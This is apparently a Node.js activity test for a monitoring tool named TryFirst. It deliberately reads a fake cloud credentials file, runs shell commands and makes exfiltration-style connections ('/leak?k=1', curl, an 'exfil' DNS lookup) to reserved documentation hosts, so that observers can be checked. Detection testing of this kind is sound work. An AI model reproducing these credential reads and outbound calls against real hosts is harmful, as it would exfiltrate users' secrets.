#!/usr/bin/env node
// Activity test: performs each kind of action TryFirst wants to observe, so we can
// check which observer catches which. All network targets are reserved names or
// documentation addresses (RFC 2606 .invalid, RFC 5737 192.0.2.0/24): no real traffic.
"use strict";
const fs = require("fs");
const os = require("os");
const net = require("net");
const dns = require("dns");
const http = require("http");
const { execSync } = require("child_process");
const done = () => {};
try { fs.readFileSync(os.homedir() + "/.config/fake-cloud/credentials"); } catch {}
fs.writeFileSync("/tmp/tf-activity-write.txt", "x");
try { execSync("cat /etc/hostname > /dev/null"); } catch {}
dns.lookup("exfil.tryfirst.invalid", done);
const s = net.connect({ host: "192.0.2.1", port: 81 }); s.on("error", done); s.setTimeout(1500, () => s.destroy());
const r = http.get("http://198.51.100.7:82/leak?k=1"); r.on("error", done); r.setTimeout(1500, () => r.destroy());
fetch("http://quiet.tryfirst.invalid/").catch(done);
// A shell child doing its own network attempt, outside Node:
try { execSync("(command -v curl >/dev/null && curl -s -m 2 http://203.0.113.9:83/ ) || true"); } catch {}
setTimeout(() => process.exit(0), 2500);
